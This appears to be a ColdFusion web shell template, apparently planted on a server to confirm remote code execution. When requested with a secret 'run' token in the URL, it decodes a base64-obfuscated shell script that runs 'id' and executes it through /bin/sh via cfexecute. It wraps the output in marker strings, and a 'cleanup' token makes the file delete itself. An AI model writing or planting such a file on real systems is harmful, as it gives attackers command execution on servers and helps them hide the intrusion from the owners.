<cfscript>
if (structKeyExists(url, "cleanup") && url.cleanup == "d1d22a5f10706c781f7793b8") {
  delerr = "";
  try { fileDelete(getCurrentTemplatePath()); } catch (any e2) { delerr = e2.message; }
  writeOutput("CLEANED_d1d22a5f10706c781f7793b8|err=" & delerr & "|exists=" & fileExists(getCurrentTemplatePath()));
} else if (structKeyExists(url, "run") && url.run == "d1d22a5f10706c781f7793b8") {
  out = "";
  try {
    s = toString(binaryDecode("KAppZAopIDI+JjEKX19yYz0kPwpwcmludGYgJ1xuX19SQ19kMWQyMmE1ZjEwNzA2Yzc4MWY3NzkzYjhfXyVzX19cbicgIiRfX3JjIgo=", "base64"), "utf-8");
    cfexecute(name="/bin/sh", arguments=["-c", s], variable="out", timeout=20);
  } catch (any e) { out = "CFEXEC_ERR:" & e.message; }
  writeOutput("BEGIN_d1d22a5f10706c781f7793b8" & chr(10) & out & chr(10) & "END_d1d22a5f10706c781f7793b8");
} else {
  writeOutput("READY_d1d22a5f10706c781f7793b8");
}
</cfscript>
